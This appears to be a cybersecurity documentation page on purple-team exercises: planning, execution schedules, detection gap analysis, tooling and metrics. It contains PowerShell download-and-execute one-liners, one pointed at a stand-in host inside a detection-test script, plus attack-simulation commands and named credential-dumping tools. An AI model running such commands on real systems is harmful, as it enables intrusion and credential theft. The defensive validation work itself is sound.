---
title: "Purple Team — Collaborative Defense Validation"
linkTitle: "Purple Team"
weight: 40
description: "Purple Team methodologies, frameworks, and practices for collaborative Red/Blue exercises. Covers ATT&CK-based validation, detection testing, and continuous improvement loops."
---

Purple Team is **not a separate team** — it's a **collaborative methodology** where Red and Blue work together to validate detections, improve coverage, and reduce risk. The goal: **measurable improvement in detection and response capability**.

---

## Purple Team vs Red Team vs Blue Team

| Aspect | Red Team | Blue Team | Purple Team |
|--------|----------|-----------|-------------|
| **Objective** | Emulate adversary | Detect & respond | Validate & improve |
| **Mindset** | Offensive | Defensive | Collaborative |
| **Secrecy** | High (stealth) | N/A (defender) | None (shared) |
| **Duration** | Weeks-months | Continuous | Session-based (1-5 days) |
| **Output** | Findings report | Alerts, cases | Detection rules, coverage map, tuned config |
| **Success Metric** | Objective achieved | MTTR, coverage | New detections, gaps closed |

---

## Purple Team Methodologies

### 1. MITRE ATT&CK-Based Validation (Most Common)
```mermaid
graph LR
    A[Select Technique] --> B[Red: Execute TTP]
    B --> C[Blue: Observe Telemetry]
    C --> D{Detected?}
    D -- Yes --> E[Validate Rule Quality]
    D -- No --> F[Gap Analysis]
    E --> G[Tune/Enrich Rule]
    F --> H[Build New Detection]
    G --> I[Re-test]
    H --> I
    I --> J[Document & Deploy]
    J --> K[Update Coverage Map]
```

### 2. TIBER-EU / CBEST / ADE (Regulated Sectors)
- **Threat Intelligence-led**: Red team receives TI on specific actor
- **Scenario-based**: Custom emulation plan approved by authority
- **Controlled execution**: Blue team aware, monitoring enhanced
- **Joint closure**: Lessons learned, detection improvement, retest

### 3. Continuous Automated Purple Teaming
- **Breach & Attack Simulation (BAS)**: Automated tools (AttackIQ, SCYTHE, Validato)
- **CI/CD Integration**: Detection tests run on every rule change
- **Daily/Weekly**: Automated technique execution + validation

---

## Purple Team Exercise Framework

### Phase 1: Planning (1-2 weeks before)
```markdown
# Purple Team Exercise Plan

## Scope
- **Techniques**: T1059.001, T1003.001, T1558.003, T1021.004, T1071.001
- **Systems**: Domain controllers, file servers, workstations (OU: CorpWorkstations)
- **Exclusions**: Production databases, HR systems, OT network
- **Time Window**: 2024-01-20 09:00 - 17:00 UTC

## Team
- **Red Lead**: Alice (operator), Bob (infrastructure)
- **Blue Lead**: Carol (Tier 2), Dave (detection engineer)
- **Observer**: Eve (SOC manager), Frank (CISO)
- **Facilitator**: Grace (purple team lead)

## Rules of Engagement
- Red: Execute techniques ONLY from approved list
- Blue: No blocking/prevention during execution (detect only)
- Both: Real-time communication via dedicated Slack channel
- Logging: All commands, timestamps, results recorded
- Cleanup: Red removes all artifacts post-exercise

## Success Criteria
- [ ] 100% of approved techniques executed
- [ ] Detection status documented for each (Detected/Partial/Missed)
- [ ] Minimum 3 new/improved detection rules created
- [ ] Coverage map updated
- [ ] Lessons learned document completed
```

### Phase 2: Execution (Exercise Day)
```
TIMEBOX: 9:00-17:00 (with 1hr lunch)

09:00  Kickoff, comms check, tool verification
09:30  Technique 1: T1059.001 PowerShell Encoded Command
       Red: Execute 5 variants (benign → malicious)
       Blue: Monitor SIEM/EDR, note alert timing/quality
10:30  Technique 2: T1003.001 LSASS Memory Access
       Red: Mimikatz, comsvcs.dll, procdump, direct syscalls
       Blue: Observe EDR behavior, Sysmon, event logs
12:00  LUNCH / Sync: Preliminary findings
13:00  Technique 3: T1558.003 Kerberoasting
       Red: Rubeus, GetUserSPNs.py, targeted vs broad
       Blue: Check AD audit, SIEM rules, honeytokens
14:30  Technique 4: T1021.004 Pass the Hash
       Red: PTH via SMB, WMI, RDP (restricted admin)
       Blue: Monitor NTLM auth, lateral movement rules
15:30  Technique 5: T1071.001 Web Protocols (C2)
       Red: Sliver HTTPS beacon, DNS fallback
       Blue: Zeek/Suricata, proxy logs, DNS analytics
16:30  Hot wash: Immediate observations, quick wins
17:00  End of execution
```

### Phase 3: Analysis (1-2 days post)
| Technique | Red Execution | Blue Observation | Detection Status | Action |
|-----------|---------------|------------------|------------------|--------|
| T1059.001 | 5 variants run | 3/5 alerted | PARTIAL | Add 2 missing variants to rule |
| T1003.001 | 4 tools used | 1/4 alerted (EDR blocked 2) | PARTIAL | Tune EDR, add Sysmon rule for procdump |
| T1558.003 | Rubeus + GetUserSPNs | Both alerted | DETECTED | Enrich with service account context |
| T1021.004 | SMB + WMI | SMB only | PARTIAL | Add WMI lateral rule |
| T1071.001 | HTTPS + DNS | HTTPS only | PARTIAL | Add DNS beaconing rule |

### Phase 4: Remediation (1-2 weeks)
```yaml
# Remediation Tracking
remediation_items:
  - id: PT-2024-001
    technique: T1059.001
    gap: "Variant 3 (pwsh -e) and Variant 5 (PS scriptblock logging bypass) not detected"
    action: "Update Sigma rule to include pwsh.exe and scriptblock logging EID 4104"
    owner: "Dave (Detection Eng)"
    due: "2024-01-31"
    status: "IN_PROGRESS"
    validation: "Re-run purple test after deploy"
  
  - id: PT-2024-002
    technique: T1003.001
    gap: "Procdump LSASS dump not detected by EDR or Sysmon"
    action: "Add Sysmon FileCreate rule for *.dmp in temp; tune EDR memory protection"
    owner: "Carol (Tier 2) + Vendor"
    due: "2024-02-07"
    status: "PLANNED"
```

---

## Detection Validation Techniques

### 1. Atomic Red Team (ART) - Unit Testing
```bash
# Install Atomic Red Team
Invoke-Expression (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/install.ps1')

# Run specific technique test
Invoke-AtomicTest T1059.001 -TestNumbers 1,2,3

# Run all tests for a technique (generates telemetry)
Invoke-AtomicTest T1003.001 -GetPreReqs
```

### 2. Stratus Red Cloud (Cloud)
```bash
# AWS/Azure/GCP technique simulation
stratus detonate aws.credential-access.ec2-instance-identity-theft
stratus detonate azure.persistence.run-command-managed-identity
stratus detonate gcp.persistence.cloud-functions-backdoor
```

### 3. Caldera (Automated Adversary Emulation)
```bash
# MITRE Caldera - Automated TTP execution
# Server
python3 server.py --insecure

# Agent (on target)
# Windows: sandcat.go -server https://caldera:8888
# Linux: sandcat.go -server https://caldera:8888

# Run adversary profile (e.g., APT29)
# UI: Adversaries → Select → Run
```

### 4. Custom Validation Scripts
```python
# purple_validate.py - Automated detection validation
import requests
import json
import time

TECHNIQUES = {
    "T1059.001": {
        "commands": [
            "powershell -enc BASE64...",
            "pwsh -encodedcommand BASE64...",
            "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://test')\""
        ],
        "expected_logs": ["Security:4688", "Sysmon:1", "PowerShell:4104"],
        "detection_rules": ["rule_powershell_encoded", "rule_powershell_download"]
    }
}

def execute_and_validate(technique_id, siem_api, e_dr_api):
    results = {}
    for cmd in TECHNIQUES[technique_id]["commands"]:
        # Execute on target (via WinRM/SSH/EDR API)
        execution_id = execute_on_target(cmd)
        
        # Wait for logs
        time.sleep(30)
        
        # Query SIEM
        alerts = query_siem(siem_api, technique_id, execution_id)
        
        results[cmd] = {
            "executed": True,
            "alerts": alerts,
            "detected": len(alerts) > 0
        }
    
    return results
```

---

## Purple Team Tooling

| Category | Tools | Purpose |
|----------|-------|---------|
| **Execution** | Atomic Red Team, Caldera, Stratus, Red Team Automation (RTA) | Controlled TTP execution |
| **Validation** | PurpleSharp, Invoke-AtomicTest, custom scripts | Automated test + verify |
| **Simulation** | AttackIQ, SCYTHE, Validato, Cymulate | BAS platforms (commercial) |
| **Collaboration** | Purple Team Exercise Framework (PTEF), MITRE ATT&CK Workbench | Planning, tracking, reporting |
| **Visualization** | ATT&CK Navigator, Heatmaps, Coverage dashboards | Gap analysis, progress tracking |

### ATT&CK Navigator Layer (Coverage Heatmap)
```json
{
  "name": "Purple Team Coverage - 2024 Q1",
  "description": "Detection coverage post-exercise",
  "domain": "enterprise-attack",
  "version": "14",
  "techniques": [
    {"techniqueID": "T1059.001", "score": 80, "comment": "Partial - 2 variants missed", "color": "#ffcc00"},
    {"techniqueID": "T1003.001", "score": 40, "comment": "Procdump missed", "color": "#ff6600"},
    {"techniqueID": "T1558.003", "score": 100, "comment": "Fully covered", "color": "#00cc00"},
    {"techniqueID": "T1021.004", "score": 60, "comment": "WMI path missing", "color": "#ff9900"},
    {"techniqueID": "T1071.001", "score": 70, "comment": "DNS beaconing gap", "color": "#ffcc00"}
  ],
  "gradient": {
    "colors": ["#ff0000", "#ffcc00", "#00cc00"],
    "minValue": 0,
    "maxValue": 100
  }
}
```

---

## Continuous Purple Teaming (CPTP)

### Integration Points
```
┌─────────────────────────────────────────────────────────────────────────────┐
│                   CONTINUOUS PURPLE TEAM PIPELINE                            │
├─────────────────────────────────────────────────────────────────────────────┤
│                                                                             │
│  THREAT INTEL          DETECTION ENG          PURPLE VALIDATION             │
│  ┌─────────────┐       ┌─────────────┐        ┌─────────────┐              │
│  │ New TTPs    │  ──▶  │ New/Updated │  ──▶   │ Auto-test   │              │
│  │ Actor Rpts  │       │ Sigma Rules │        │ (ART/Caldera)│              │
│  │ Vuln Exploits       │ Unit Tests  │        │ CI/CD Gate  │              │
│  └─────────────┘       └─────────────┘        └──────┬──────┘              │
│                                                      │                      │
│  COVERAGE MAP ◀──────────────────────────────────────┘                      │
│  ┌─────────────┐                                                           │
│  │ ATT&CK      │                                                           │
│  │ Heatmap     │                                                           │
│  │ Gap Report  │                                                           │
│  │ Trend       │                                                           │
│  └─────────────┘                                                           │
│                                                                             │
└─────────────────────────────────────────────────────────────────────────────┘
```

### GitHub Actions: Detection Validation Gate
```yaml
# .github/workflows/purple-validation.yml
name: Purple Team Validation
on:
  pull_request:
    paths: ['detections/**/*.yml']

jobs:
  purple-test:
    runs-on: [self-hosted, purple-range]
    steps:
      - uses: actions/checkout@v4
      
      - name: Deploy Rules to Staging SIEM
        run: python deploy.py --env staging --rules ${{ github.event.pull_request.changed_files }}
      
      - name: Run Atomic Tests for Changed Techniques
        run: |
          python run_atomic_tests.py --techniques ${{ github.event.pull_request.techniques }}
      
      - name: Validate Detections Fired
        run: |
          python validate_detections.py --techniques ${{ github.event.pull_request.techniques }} --min-coverage 1
      
      - name: Update Coverage Map
        run: |
          python update_coverage.py --pr ${{ github.event.pull_request.number }}
      
      - name: Comment PR with Results
        uses: actions/github-script@v7
        with:
          script: |
            const fs = require('fs');
            const results = JSON.parse(fs.readFileSync('purple_results.json'));
            const body = `## Purple Team Validation Results\n${results.summary}`;
            github.rest.issues.createComment({owner: context.repo.owner, repo: context.repo.repo, issue_number: context.issue.number, body});
```

---

## Purple Team Metrics

| Metric | Target | Measurement |
|--------|--------|-------------|
| **Exercises per Quarter** | ≥ 4 | Scheduled + ad-hoc |
| **Techniques Tested per Exercise** | 5-15 | Scope-dependent |
| **Detection Rate (Tested Techniques)** | > 80% | Detected / Executed |
| **New Detections Created per Exercise** | ≥ 3 | Rules deployed to prod |
| **Coverage Improvement per Quarter** | +5% ATT&CK sub-techniques | Navigator heatmap delta |
| **Mean Time to Detection (Validated)** | < 15 min | Exercise telemetry |
| **False Positive Reduction** | > 20% per quarter | Tuning tickets closed |

---

## Common Pitfalls & Anti-Patterns

| Pitfall | Symptom | Fix |
|---------|---------|-----|
| **Red vs Blue (Adversarial)** | Red hides, Blue blocks, no sharing | Facilitator enforces collaboration; shared comms |
| **Scope Creep** | Exercise runs 3 days, tests 50 techniques | Time-box (1 day), limit to 5-10 techniques |
| **No Blue Prep** | Blue hasn't tuned rules, logs missing | Pre-exercise: verify logging, deploy baseline rules |
| **No Documentation** | Findings lost, no tracking | Dedicated scribe, shared doc, Jira tickets created live |
| **One-and-Done** | Exercise done, no follow-up | Remediation sprint, re-test, continuous pipeline |
| **Tool Focus** | Debating tools, not detections | Focus on ATT&CK technique + telemetry + rule |
| **No Executive Visibility** | CISO unaware of gaps | Executive summary, risk heatmap, budget justification |

---

## Purple Team Exercise Templates

### Template 1: Quick Validation (2 hours)
- **Scope**: 1-3 techniques, single system
- **Team**: 1 Red, 1 Blue, 1 Facilitator
- **Output**: Detection status, 1-2 rule updates

### Template 2: Standard Exercise (1 day)
- **Scope**: 5-10 techniques, multiple systems
- **Team**: 2 Red, 2-3 Blue, 1 Facilitator, 1 Scribe
- **Output**: Coverage map, 3-5 rule updates, remediation plan

### Template 3: Comprehensive (2-3 days)
- **Scope**: Full kill chain, threat actor emulation
- **Team**: Full Red + Blue, Facilitator, Observer, Scribe
- **Output**: Full report, 10+ rule updates, architecture changes

### Template 4: Cloud/Identity Focused (1 day)
- **Scope**: Cloud TTPs (AWS/Azure/GCP), Identity (Entra ID, Okta)
- **Team**: Cloud Red, Cloud Blue, Identity specialist
- **Output**: Cloud detection rules, IAM policy improvements

---

## Getting Started

### Prerequisites
- Red Team: ATT&CK fluency, tool proficiency, OpSec
- Blue Team: SIEM/EDR query skills, detection engineering basics
- Both: Shared vocabulary (ATT&CK), communication discipline

### First Exercise Checklist
- [ ] Leadership buy-in (time, resources, no-blame culture)
- [ ] ATT&CK Navigator layer for current coverage
- [ ] 5 techniques selected (mix of covered/gaps)
- [ ] Test environment (isolated, representative)
- [ ] Logging verified on target systems
- [ ] Communication channel established (Slack/Teams)
- [ ] Facilitator assigned (neutral party)
- [ ] Documentation template ready
- [ ] Remediation sprint scheduled (within 2 weeks)

### Resources
- **MITRE ATT&CK Workbench**: Custom matrices, layer management
- **Purple Team Exercise Framework (PTEF)**: Structured methodology
- **Atomic Red Team**: https://github.com/redcanaryco/atomic-red-team
- **Caldera**: https://github.com/mitre/caldera
- **Stratus Red Cloud**: https://stratus-red-cloud.cloud/
- **ATT&CK Navigator**: https://mitre-attack.github.io/attack-navigator/

---

## Next Steps

- **[Red Team Tools →](/cybersecurity/red-team/tools/)** — Techniques to validate
- **[Blue Team Tools →](/cybersecurity/blue-team/tools/)** — Detection capabilities
- **[Detection Engineering →](/cybersecurity/blue-team/detection-engineering/)** — Rule development lifecycle
- **[Fundamentals →](/cybersecurity/fundamentals/)** — Underlying theory